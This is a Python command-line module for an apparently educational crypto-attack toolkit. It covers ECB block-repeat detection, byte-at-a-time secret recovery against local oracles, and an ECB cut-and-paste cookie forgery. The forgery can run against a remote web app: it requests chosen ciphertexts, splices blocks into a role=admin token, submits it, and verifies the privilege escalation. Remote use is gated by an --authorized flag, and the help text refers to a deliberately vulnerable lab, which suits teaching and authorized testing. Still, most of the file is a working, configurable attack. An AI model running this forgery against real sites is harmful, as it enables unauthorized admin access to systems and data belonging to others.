from __future__ import annotations

import argparse
import http.cookiejar
import json
import re
import ssl
import sys
import urllib.error
import urllib.parse
import urllib.request
from collections.abc import Iterable, Sequence

from modecrypt.attacks.base import AttackResult
from modecrypt.attacks.ecb.byte_at_a_time import (
    find_block_size_and_extra_len,
    find_prefix_len,
    recover_secret,
)
from modecrypt.attacks.ecb.copy_and_paste import (
    BLOCK_SIZE,
    DEFAULT_PREFIX,
    DEFAULT_SUFFIX,
    DEFAULT_TARGET_ROLE,
    PastePlan,
    forge_role_profile,
    plan_paste,
    splice,
)
from modecrypt.attacks.ecb.detect import best_candidate, classify, detect_ecb
from modecrypt.attacks.ecb.oracle import ECBOracle, PrefixedECBOracle, ProfileOracle

PROG = "modecrypt"
VERSION = "0.1.0"

DEFAULT_RECOVER_SECRET = "flag{ecb_is_not_semantically_secure}"

COPY_AND_PASTE_CANONICAL = "copy_and_paste"
COPY_AND_PASTE_ALIASES = [
    "copy-and-paste",
    "copyandpaste",
    "cut_and_paste",
    "cut-and-paste",
    "cut_paste",
    "cut-paste",
    "cutandpaste",
    "forge-admin",
    "forge_admin",
    "role-forgery",
]

_GROUPS = {"ecb", "attacks", "attack", "modecrypt", PROG}

DEFAULT_ROLE_PATTERNS = [
    r'role\s+[A-Za-z0-9_-]+["\']?\s*>\s*([^<\s]+)\s*<',
    r'"role"\s*:\s*"([^"]+)"',
    r"role\s*['\"]?\s*[:=]\s*['\"]?([A-Za-z0-9_-]+)",
    r'class\s*=\s*["\'][^"\']*\brole\s+([A-Za-z0-9_-]+)',
]


def normalize_argv(argv: Sequence[str]) -> list[str]:
    out: list[str] = []
    for tok in argv:
        norm = tok.replace("\\", "/").replace(".", "/")
        parts = norm.split("/")
        if len(parts) >= 2 and parts[0].lower() in _GROUPS and all(parts):
            out.extend(parts)
        else:
            out.append(tok)
    return out


class _NoRedirect(urllib.request.HTTPRedirectHandler):

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def _build_opener(insecure: bool) -> urllib.request.OpenerDirector:
    ctx = ssl.create_default_context()
    if insecure:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    return urllib.request.build_opener(
        _NoRedirect(),
        urllib.request.HTTPSHandler(context=ctx),
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()),
    )


class HttpResult:
    def __init__(self, status: int, body: bytes, headers, url: str):
        self.status = status
        self.body = body
        self.headers = headers
        self.url = url

    def header_all(self, name: str) -> list[str]:
        try:
            vals = self.headers.get_all(name)
        except AttributeError:
            vals = None
        if vals:
            return vals
        v = self.headers.get(name) if hasattr(self.headers, "get") else None
        if v is None:
            return []
        return v if isinstance(v, list) else [v]


def http_request(
    url: str,
    *,
    method: str = "GET",
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    cookies: str | None = None,
    timeout: float = 15.0,
    insecure: bool = False,
) -> HttpResult:
    req = urllib.request.Request(url, data=data, method=method.upper())
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if cookies:
        req.add_header("Cookie", cookies)
    opener = _build_opener(insecure)
    try:
        resp = opener.open(req, timeout=timeout)
        return HttpResult(resp.status, resp.read(), resp.headers, resp.url)
    except urllib.error.HTTPError as e:
        body = e.read() if hasattr(e, "read") else b""
        return HttpResult(e.code, body, e.headers, url)


def _join(base: str, endpoint: str) -> str:
    if endpoint.startswith(("http://", "https://")):
        return endpoint
    return base.rstrip("/") + "/" + endpoint.lstrip("/")


def _parse_kv(items: Iterable[str]) -> dict[str, str]:
    out: dict[str, str] = {}
    for item in items:
        if "=" in item:
            k, v = item.split("=", 1)
            out[k.strip()] = v.strip()
        elif item.strip():
            out[item.strip()] = ""
    return out


def _parse_headers(items: Iterable[str]) -> dict[str, str]:
    out: dict[str, str] = {}
    for item in items:
        if ":" in item:
            k, v = item.split(":", 1)
            out[k.strip()] = v.strip()
        elif item.strip():
            out[item.strip()] = ""
    return out


def _set_cookie_pairs(set_cookie_headers: list[str]) -> list[tuple[str, str]]:
    pairs = []
    for header in set_cookie_headers:
        first = header.split(";", 1)[0].strip()
        if "=" in first:
            name, value = first.split("=", 1)
            pairs.append((name.strip(), urllib.parse.unquote(value.strip())))
    return pairs


def _looks_like_hex(s: str) -> bool:
    s = s.strip()
    return len(s) >= 2 and len(s) % 2 == 0 and re.fullmatch(r"[0-9a-fA-F]+", s) is not None


def _looks_like_b64(s: str) -> bool:
    s = s.strip()
    return len(s) >= 4 and len(s) % 4 == 0 and re.fullmatch(r"[A-Za-z0-9+/=\s]+", s) is not None


def extract_ciphertext(
    result: HttpResult,
    *,
    capture: str,
    json_key: str,
    cookie_name: str,
    capture_format: str,
) -> bytes:
    import base64

    body = result.body
    text = body.decode("utf-8", errors="replace").strip()

    def decode_value(val: str) -> bytes:
        val = val.strip()
        if capture_format == "base64" or (
            capture_format == "auto" and not _looks_like_hex(val) and _looks_like_b64(val)
        ):
            return base64.b64decode(val)
        if capture_format == "raw":
            return val.encode("latin1")
        if _looks_like_hex(val):
            return bytes.fromhex(val)
        return val.encode("latin1")

    norm_capture = "cookie" if capture == "signup" else capture
    modes = [norm_capture] if norm_capture != "auto" else ["json", "cookie", "hex", "raw"]

    for mode in modes:
        if mode == "json":
            try:
                doc = json.loads(text)
            except (ValueError, TypeError):
                continue
            val = _find_json_value(doc, json_key)
            if isinstance(val, str) and val.strip():
                return decode_value(val)
            if isinstance(val, list):
                try:
                    return bytes(int(x) for x in val)
                except (TypeError, ValueError):
                    pass
        elif mode == "cookie":
            for name, value in _set_cookie_pairs(result.header_all("Set-Cookie")):
                if name == cookie_name and value:
                    return decode_value(value)
        elif mode in ("hex", "ciphertext_hex"):
            if _looks_like_hex(text):
                return bytes.fromhex(text)
        elif mode == "base64":
            return base64.b64decode(text)
        elif mode == "raw":
            return body

    raise ValueError(
        "could not extract ciphertext from oracle response "
        f"(capture={capture}, json_key={json_key!r}, cookie_name={cookie_name!r}, "
        f"status={result.status}, body[:80]={text[:80]!r})"
    )


def _find_json_value(doc, key: str):
    if isinstance(doc, dict):
        if key in doc:
            return doc[key]
        for v in doc.values():
            if isinstance(v, dict) and key in v:
                return v[key]
    return None


def remote_ciphertext(
    *,
    base_url: str,
    endpoint: str,
    email: str,
    method: str,
    param: str,
    extra_params: dict[str, str],
    capture: str,
    json_key: str,
    cookie_name: str,
    capture_format: str,
    headers: dict[str, str],
    cookies: str | None,
    timeout: float,
    insecure: bool,
    oracle_url_template: str | None,
) -> bytes:
    form_fields = {param: email, **extra_params}

    if oracle_url_template:
        email_q = urllib.parse.quote(email, safe="")
        url = oracle_url_template.format(
            email=email_q,
            email_raw=email,
            **{k: urllib.parse.quote(v, safe="") for k, v in extra_params.items()},
        )
        req_url, data = url, None
        if method.upper() == "POST":
            data = urllib.parse.urlencode(form_fields).encode()
    else:
        url = _join(base_url, endpoint)
        if method.upper() == "GET":
            sep = "&" if "?" in url else "?"
            url = url + sep + urllib.parse.urlencode(form_fields)
            req_url, data = url, None
        else:
            req_url, data = url, urllib.parse.urlencode(form_fields).encode()

    req_headers = dict(headers)
    if data is not None:
        req_headers.setdefault("Content-Type", "application/x-www-form-urlencoded")

    result = http_request(
        req_url,
        method=method,
        data=data,
        headers=req_headers,
        cookies=cookies,
        timeout=timeout,
        insecure=insecure,
    )
    return extract_ciphertext(
        result,
        capture=capture,
        json_key=json_key,
        cookie_name=cookie_name,
        capture_format=capture_format,
    )


def extract_role(body: str, patterns: Sequence[str]) -> str | None:
    for pat in patterns:
        m = re.search(pat, body, re.IGNORECASE)
        if m and m.group(1):
            return m.group(1).strip()
    return None


def verify_escalation(
    *,
    base_url: str,
    forged_hex: str,
    cookie_name: str,
    verify_endpoint: str,
    expect_role: str,
    role_patterns: Sequence[str],
    headers: dict[str, str],
    timeout: float,
    insecure: bool,
    submit: bool,
    submit_endpoint: str,
    submit_param: str,
    cookies: str | None,
) -> dict:
    jar_opener = _build_opener(insecure)
    info: dict = {"submitted": False, "verify_endpoint": verify_endpoint}

    if submit:
        submit_url = _join(base_url, submit_endpoint)
        data = urllib.parse.urlencode({submit_param: forged_hex}).encode()
        req = urllib.request.Request(submit_url, data=data, method="POST")
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
        for k, v in headers.items():
            req.add_header(k, v)
        if cookies:
            req.add_header("Cookie", cookies)
        try:
            jar_opener.open(req, timeout=timeout)
        except urllib.error.HTTPError:
            pass
        info["submitted"] = True
        info["submit_endpoint"] = submit_endpoint

    verify_url = _join(base_url, verify_endpoint)
    req = urllib.request.Request(verify_url, method="GET")
    for k, v in headers.items():
        req.add_header(k, v)
    cookie_header = f"{cookie_name}={forged_hex}"
    if cookies:
        cookie_header = cookies + "; " + cookie_header
    req.add_header("Cookie", cookie_header)
    try:
        resp = jar_opener.open(req, timeout=timeout)
        body = resp.read().decode("utf-8", errors="replace")
        status = resp.status
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", errors="replace")
        status = e.code

    role = extract_role(body, role_patterns)
    escalated = (role or "").lower() == expect_role.lower() or (
        role is None and expect_role.lower() in body.lower()
    )
    info.update(
        {
            "status": status,
            "role": role,
            "expect_role": expect_role,
            "escalated": escalated,
            "body_excerpt": body[:400],
        }
    )
    return info


def run_copy_and_paste(args: argparse.Namespace) -> dict:
    target_url = args.target or args.url or args.base_url
    remote = bool(target_url) and not args.local

    prefix: str = args.prefix
    base_hex = args.base_ciphertext
    crafted_hex = args.crafted_ciphertext
    remote_or_manual = remote or bool(base_hex or crafted_hex)
    if args.suffix is not None:
        suffix = args.suffix
    elif remote_or_manual:
        suffix = f"&uid={args.uid}&{args.role_field}="
    else:
        suffix = DEFAULT_SUFFIX
    target_role: str = args.target_role
    filler: str = args.filler

    block_size = BLOCK_SIZE if not remote and not (args.base_ciphertext or args.crafted_ciphertext) else args.block_size

    plan: PastePlan = plan_paste(
        target_role=target_role,
        prefix=prefix,
        suffix=suffix,
        block_size=block_size,
        filler=filler,
    )

    oracle_kwargs = {
        "base_url": target_url,
        "endpoint": args.oracle_endpoint,
        "method": args.oracle_method,
        "param": args.oracle_param,
        "extra_params": _parse_kv(args.oracle_extra),
        "capture": args.capture,
        "json_key": args.json_key,
        "cookie_name": args.cookie_name,
        "capture_format": args.capture_format,
        "headers": _parse_headers(args.header),
        "cookies": args.cookie,
        "timeout": args.timeout,
        "insecure": args.insecure,
        "oracle_url_template": args.oracle_url_template,
    }

    if remote or base_hex or crafted_hex:
        if base_hex:
            base_ct = bytes.fromhex(base_hex.strip())
        elif remote:
            base_ct = remote_ciphertext(email=plan.base_email, **oracle_kwargs)
        else:
            raise ValueError("--base-ciphertext requires a remote --target or use --local")

        if crafted_hex:
            crafted_ct = bytes.fromhex(crafted_hex.strip())
        elif remote:
            crafted_ct = remote_ciphertext(email=plan.crafted_email, **oracle_kwargs)
        else:
            raise ValueError("--crafted-ciphertext requires a remote --target or use --local")

        forged = splice(base_ct, crafted_ct, plan)
        mode = "remote" if remote else "manual-ciphertexts"
        base_len = len(base_ct)
        crafted_len = len(crafted_ct)
        result_fields = None
    else:
        oracle = ProfileOracle()
        forged = forge_role_profile(
            oracle,
            target_role=target_role,
            prefix=prefix,
            suffix=suffix,
            block_size=block_size,
            filler=filler,
        )
        result_fields = oracle.parse_role(forged)
        mode = "local"
        base_len = crafted_len = None

    forged_hex = forged.hex()

    result: dict = {
        "attack": "ecb-copy-and-paste",
        "mode": mode,
        "block_size": block_size,
        "target_role": target_role,
        "original_role": args.original_role,
        "plan": plan.describe(),
        "base_ciphertext_len": base_len,
        "crafted_ciphertext_len": crafted_len,
        "forged_ciphertext_hex": forged_hex,
        "forged_ciphertext_len": len(forged),
        "forged_blocks": len(forged) // block_size,
    }
    if mode == "local":
        result["forged_fields"] = result_fields
        result["role_is_target"] = (result_fields or {}).get("role") == target_role

    if args.verify and remote:
        patterns = list(args.role_pattern) if args.role_pattern else list(DEFAULT_ROLE_PATTERNS)
        result["verification"] = verify_escalation(
            base_url=target_url,
            forged_hex=forged_hex,
            cookie_name=args.cookie_name,
            verify_endpoint=args.verify_endpoint,
            expect_role=args.expect_role or target_role,
            role_patterns=patterns,
            headers=_parse_headers(args.header),
            timeout=args.timeout,
            insecure=args.insecure,
            submit=args.submit,
            submit_endpoint=args.submit_endpoint,
            submit_param=args.submit_param,
            cookies=args.cookie,
        )

    result["attack_result"] = _copy_and_paste_result(result, target_role).as_dict()
    return result


def _copy_and_paste_result(result: dict, target_role: str) -> AttackResult:
    objective = f"Escalate a normal user to role={target_role}"
    evidence = [
        f"run mode: {result['mode']}",
        (
            f"forged a {result['forged_ciphertext_len']}-byte token "
            f"({result['forged_blocks']} blocks)"
        ),
    ]

    verification = result.get("verification")
    if result["mode"] == "local":
        evidence.append(f"in-process oracle decoded fields: {result.get('forged_fields')}")
        status = "SUCCESS" if result.get("role_is_target") else "FAILED"
    elif verification is not None:
        evidence.append(
            f"verify endpoint {verification.get('verify_endpoint')!r} "
            f"returned HTTP {verification.get('status')}"
        )
        evidence.append(f"observed role: {verification.get('role')!r}")
        status = "SUCCESS" if verification.get("escalated") else "FAILED"
    else:
        evidence.append("forged token was not verified against a target")
        status = "UNVERIFIED"

    return AttackResult(
        mode="ECB",
        objective=objective,
        status=status,
        evidence=tuple(evidence),
    )


def _add_copy_and_paste(ecb_subs) -> None:
    cp = ecb_subs.add_parser(
        COPY_AND_PASTE_CANONICAL,
        aliases=COPY_AND_PASTE_ALIASES,
        help="live ECB cut-and-paste cookie forgery (escalate normal user -> admin)",
        description="ECB copy-and-paste: forge a token (e.g. role=admin) by splicing an "
        "already-encrypted block. Local demo by default; pass --target for a remote "
        "intentionally-vulnerable web app (e.g. labs/ecb_web_demo).",
    )

    tgt = cp.add_argument_group("target")
    tgt.add_argument("--local", action="store_true",
                     help="Run against the built-in intentionally-vulnerable in-process oracle (default when no --target).")
    tgt.add_argument("--target", dest="target", metavar="URL",
                     help="Base URL of the intentionally vulnerable web app (remote mode).")
    tgt.add_argument("--url", dest="url", metavar="URL", help="Alias for --target.")
    tgt.add_argument("--base-url", dest="base_url", metavar="URL", help="Alias for --target.")
    tgt.add_argument("--authorized", action="store_true",
                     help="Confirm you own or have written permission to test the remote "
                          "--target. Required for any network request; local mode never needs it.")
    tgt.add_argument("--no-login", dest="no_login", action="store_true",
                     help="Don't sign up or install a cookie on the target; read ciphertext "
                          "straight from the chosen-email oracle endpoint (already the default path).")
    tgt.add_argument("--base-ciphertext", metavar="HEX", help="Skip request #1: supply base ciphertext hex.")
    tgt.add_argument("--crafted-ciphertext", metavar="HEX", help="Skip request #2: supply crafted ciphertext hex.")

    orc = cp.add_argument_group("oracle (remote)")
    orc.add_argument("--oracle-endpoint", default="/api/cookie-for", metavar="PATH",
                     help="Endpoint returning ciphertext for a chosen email. Default /api/cookie-for. "
                          "Use /signup with --capture cookie for a classic signup form.")
    orc.add_argument("--oracle-url-template", metavar="URL",
                     help="Full URL template overriding --oracle-endpoint; {email} is substituted.")
    orc.add_argument("--oracle-method", default="GET", choices=["GET", "POST", "get", "post"], help="HTTP method. Default GET.")
    orc.add_argument("--oracle-param", default="email", metavar="NAME", help="Name of the email field/query param. Default 'email'.")
    orc.add_argument("--oracle-extra", action="append", default=[], metavar="K=V",
                     help="Extra field/query param to send with each oracle request (repeatable).")
    orc.add_argument("--capture", default="auto",
                     choices=["auto", "json", "cookie", "signup", "hex", "ciphertext_hex", "base64", "raw"],
                     help="How to extract ciphertext. 'cookie'/'signup' read Set-Cookie. Default auto.")
    orc.add_argument("--json-key", default="ciphertext_hex", metavar="KEY", help="JSON key holding ciphertext. Default ciphertext_hex.")
    orc.add_argument("--capture-format", default="auto", choices=["auto", "hex", "base64", "raw"],
                     help="Encoding of extracted ciphertext. Default auto.")
    orc.add_argument("--cookie-name", default="session", metavar="NAME", help="Session cookie name. Default 'session'.")
    orc.add_argument("--header", action="append", default=[], metavar="NAME: VALUE", help="Extra HTTP header (repeatable).")
    orc.add_argument("--cookie", metavar="COOKIE", help="Extra Cookie header to send with requests.")
    orc.add_argument("--timeout", type=float, default=15.0, metavar="SECONDS", help="HTTP timeout. Default 15.")
    orc.add_argument("--insecure", action="store_true", help="Skip TLS certificate verification.")

    tok = cp.add_argument_group("token shape")
    tok.add_argument("--prefix", default=DEFAULT_PREFIX, metavar="STR", help="Literal token prefix before attacker input. Default 'email='.")
    tok.add_argument("--suffix", default=None, metavar="STR",
                     help="Literal token suffix before the role value. Default '&uid=<uid>&<role-field>='.")
    tok.add_argument("--uid", default="10", metavar="STR", help="uid value in the suffix. Default 10.")
    tok.add_argument("--role-field", default="role", metavar="NAME", help="Name of the role field. Default 'role'.")
    tok.add_argument("--original-role", default="user", metavar="STR", help="Role the server assigns normally. Default 'user'.")
    tok.add_argument("--target-role", "--role", dest="target_role", default=DEFAULT_TARGET_ROLE, metavar="STR",
                     help="Role to forge. Default 'admin'.")
    tok.add_argument("--block-size", type=int, default=BLOCK_SIZE, metavar="N", help="Cipher block size in bytes. Default 16.")
    tok.add_argument("--filler", default="A", metavar="CHAR", help="Filler byte/char for alignment. Default 'A'.")

    ver = cp.add_argument_group("submit + verify (remote)")
    ver.add_argument("--submit", dest="submit", action="store_true", help="POST the forged cookie back (see --submit-endpoint).")
    ver.add_argument("--no-submit", dest="submit", action="store_false", help=argparse.SUPPRESS)
    ver.set_defaults(submit=False)
    ver.add_argument("--submit-endpoint", default="/set-cookie", metavar="PATH", help="Where to POST the forged cookie. Default /set-cookie.")
    ver.add_argument("--submit-param", default="cookie_hex", metavar="NAME", help="Form field name for the forged cookie. Default cookie_hex.")
    ver.add_argument("--verify", dest="verify", action="store_true", default=None,
                     help="After forging, check privilege escalation (default on in remote mode).")
    ver.add_argument("--no-verify", dest="verify", action="store_false", help="Do not verify.")
    ver.add_argument("--verify-endpoint", default="/", metavar="PATH", help="Page to check for admin. Default /.")
    ver.add_argument("--expect-role", metavar="STR", help="Role string to look for on verify. Default = target role.")
    ver.add_argument("--role-pattern", action="append", default=[], metavar="REGEX",
                     help="Extra regex (group 1 = role) to extract role from verify page (repeatable).")

    out = cp.add_argument_group("output")
    out.add_argument("--json", action="store_true", help="Emit full result as JSON on stdout.")
    out.add_argument("-o", "--output", metavar="FILE", help="Write forged ciphertext hex to FILE.")
    out.add_argument("-q", "--quiet", action="store_true", help="Only print the forged ciphertext hex.")

    cp.set_defaults(func=_cmd_copy_and_paste)


def _add_detect(ecb_subs) -> None:
    d = ecb_subs.add_parser(
        "detect",
        help="repeated-block ECB detection on a ciphertext",
        description="Split a ciphertext into blocks and report repeats, the ECB tell-tale. "
        "A positive verdict is a candidate, not proof.",
    )
    src = d.add_mutually_exclusive_group(required=True)
    src.add_argument("--hex", metavar="HEX", help="Ciphertext as a hex string.")
    src.add_argument("--file", metavar="FILE", help="Read raw ciphertext bytes from FILE.")
    d.add_argument("-v", "--verbose", action="store_true",
                   help="Also print which blocks repeat and at which block indices.")
    d.set_defaults(func=_cmd_detect)


def _add_recover(ecb_subs) -> None:
    r = ecb_subs.add_parser(
        "recover",
        help="byte-at-a-time secret recovery against a local oracle",
        description="Recover the secret a local ECB oracle appends after attacker input, "
        "one byte at a time. No key, no server.",
    )
    r.add_argument("--secret", default=DEFAULT_RECOVER_SECRET, metavar="STR",
                   help="Secret the demo oracle hides. Default %(default)r.")
    r.add_argument("--prefix", action="store_true",
                   help="Use the harder PrefixedECBOracle (unknown random prefix before attacker input).")
    r.set_defaults(func=_cmd_recover)


def _add_demo(ecb_subs) -> None:
    dm = ecb_subs.add_parser(
        "demo",
        help="offline walkthrough: detection + byte-at-a-time + cut-and-paste",
        description="Run detection, byte-at-a-time recovery and cut-and-paste forgery "
        "against in-process oracles. No server needed.",
    )
    dm.set_defaults(func=_cmd_demo)


def _add_ecb_commands(mode_subs) -> argparse.ArgumentParser:
    ecb = mode_subs.add_parser("ecb", help="ECB-mode attacks: detect, recover, cut-paste, demo")
    ecb_subs = ecb.add_subparsers(dest="technique", metavar="<technique>")
    _add_detect(ecb_subs)
    _add_recover(ecb_subs)
    _add_copy_and_paste(ecb_subs)
    _add_demo(ecb_subs)
    ecb.set_defaults(_node_help=ecb.print_help)
    return ecb


add_ecb_commands = _add_ecb_commands


def _cmd_copy_and_paste(args: argparse.Namespace) -> int:
    remote = bool(args.target or args.url or args.base_url) and not args.local
    if remote and not args.authorized:
        print(
            f"{PROG}: error: --authorized is required for a remote --target; "
            "only test systems you own or have written permission to assess",
            file=sys.stderr,
        )
        return 2

    try:
        result = run_copy_and_paste(args)
    except (urllib.error.URLError, TimeoutError, ConnectionError) as e:
        reason = getattr(e, "reason", e)
        print(f"{PROG}: error: could not reach target: {reason}", file=sys.stderr)
        return 2
    except Exception as e:  # noqa: BLE001 - CLI boundary: report cleanly
        print(f"{PROG}: error: {e}", file=sys.stderr)
        return 1

    forged_hex = result["forged_ciphertext_hex"]

    if args.output:
        with open(args.output, "w", encoding="ascii") as fh:
            fh.write(forged_hex + "\n")

    verification = result.get("verification")
    escalated = verification.get("escalated") if verification else None

    if args.json:
        print(json.dumps(result, indent=2, sort_keys=True))
    elif args.quiet:
        print(forged_hex)
    else:
        _render_human(result)

    if verification is not None:
        return 0 if escalated else 2
    return 0


def _label(label: str, value: object) -> None:
    print(f"{label:<11}{value}")


def _render_human(result: dict) -> None:
    ar = result["attack_result"]
    _label("Attack", "ECB copy-and-paste")
    _label("Run mode", result["mode"])
    _label("Mode", ar["mode"])
    _label("Objective", ar["objective"])
    _label("Block size", result["block_size"])
    _label("Forged", result["forged_ciphertext_hex"])
    _label("Blocks", f"{result['forged_blocks']} ({result['forged_ciphertext_len']} bytes)")

    if result["mode"] == "local":
        _label("Fields", result.get("forged_fields"))

    verification = result.get("verification")
    if verification is not None:
        _label(
            "Verify",
            f"HTTP {verification.get('status')}  role={verification.get('role')!r}  "
            f"escalated={verification.get('escalated')}",
        )

    for observation in ar["evidence"]:
        _label("Evidence", observation)
    _label("Result", ar["status"])


def _print_repeats(result: dict) -> None:
    e = sys.stderr
    print(
        f"  block_size={result['block_size']}  total_blocks={result['total_blocks']}  "
        f"duplicate_blocks={result['duplicate_blocks']}  score={result['score']:.3f}",
        file=e,
    )
    repeated = result["repeated"]
    if not repeated:
        print("  (no blocks repeat at this block size)", file=e)
        return
    for blk_hex, indices in sorted(repeated.items(), key=lambda kv: kv[1][0]):
        print(f"    block {blk_hex} repeats at block indices {indices}", file=e)


def _cmd_detect(args: argparse.Namespace) -> int:
    try:
        if args.hex is not None:
            ciphertext = bytes.fromhex(args.hex.strip())
        else:
            with open(args.file, "rb") as fh:
                ciphertext = fh.read()
    except (ValueError, OSError) as e:
        print(f"{PROG}: error: {e}", file=sys.stderr)
        return 2

    results = detect_ecb(ciphertext)
    best = best_candidate(results)
    chosen = best if best is not None else (results[0] if results else None)
    objective = "Identify ECB mode from repeated ciphertext blocks"

    if chosen is None:
        ar = AttackResult(
            mode="ECB",
            objective=objective,
            status="UNVERIFIED",
            evidence=("ciphertext length is not a multiple of a common block size (16 or 8)",),
        )
        _label("Attack", "ECB detection")
        _label("Mode", ar.mode)
        _label("Objective", ar.objective)
        _label("Verdict", "INCONCLUSIVE")
        for observation in ar.evidence:
            _label("Evidence", observation)
        _label("Result", ar.status)
        return 1

    status = "SUCCESS" if best is not None else "UNVERIFIED"
    ar = AttackResult(
        mode="ECB",
        objective=objective,
        status=status,
        evidence=(
            (
                f"{chosen['duplicate_blocks']} duplicate of {chosen['total_blocks']} blocks "
                f"at block size {chosen['block_size']} (score {chosen['score']:.3f})"
            ),
        ),
    )
    _label("Attack", "ECB detection")
    _label("Mode", ar.mode)
    _label("Objective", ar.objective)
    _label("Block size", chosen["block_size"])
    _label("Verdict", classify(chosen))
    for observation in ar.evidence:
        _label("Evidence", observation)
    _label("Result", ar.status)
    if args.verbose:
        _print_repeats(chosen)
    return 0 if best is not None else 1


def _cmd_recover(args: argparse.Namespace) -> int:
    secret = args.secret.encode()
    try:
        if args.prefix:
            oracle = PrefixedECBOracle(secret)
            block_size, _ = find_block_size_and_extra_len(oracle)
            prefix_len = find_prefix_len(oracle, block_size)
            recovered = recover_secret(oracle, prefix_len=prefix_len)
        else:
            oracle = ECBOracle(secret)
            recovered = recover_secret(oracle)
    except Exception as ex:  # noqa: BLE001 - CLI boundary: report cleanly
        print(f"{PROG}: error: {ex}", file=sys.stderr)
        return 2

    match = recovered == secret
    oracle_name = "PrefixedECBOracle" if args.prefix else "ECBOracle"
    evidence = [f"oracle: {oracle_name}"]
    if args.prefix:
        evidence.append(f"detected prefix length: {prefix_len} (actual {len(oracle._prefix)})")
    evidence.append(f"recovered {len(recovered)} bytes; match={match}")
    ar = AttackResult(
        mode="ECB",
        objective="Recover the secret an ECB oracle appends after attacker input",
        status="SUCCESS" if match else "FAILED",
        evidence=tuple(evidence),
    )

    _label("Attack", "ECB byte-at-a-time recovery")
    _label("Mode", ar.mode)
    _label("Objective", ar.objective)
    _label("Oracle", oracle_name)
    if args.prefix:
        _label("Prefix len", f"{prefix_len} (actual {len(oracle._prefix)})")
    _label("Secret", repr(secret))
    _label("Recovered", repr(recovered))
    for observation in ar.evidence:
        _label("Evidence", observation)
    _label("Result", ar.status)
    return 0 if match else 1


def _cmd_demo(args: argparse.Namespace) -> int:
    from modecrypt.attacks.ecb import demo as _demo

    _demo.demo_detection()
    _demo.demo_byte_at_a_time()
    _demo.demo_cut_paste()
    print()
    return 0


def dispatch(parser: argparse.ArgumentParser, args: argparse.Namespace) -> int:
    func = getattr(args, "func", None)
    if func is None:
        node_help = getattr(args, "_node_help", None)
        if node_help is not None:
            node_help()
        else:
            parser.print_help()
        return 0

    if func is _cmd_copy_and_paste:
        if getattr(args, "no_login", False):
            args.submit = False
        remote = bool((args.target or args.url or args.base_url) and not args.local)
        if getattr(args, "verify", None) is None:
            args.verify = remote or args.submit

    return func(args)
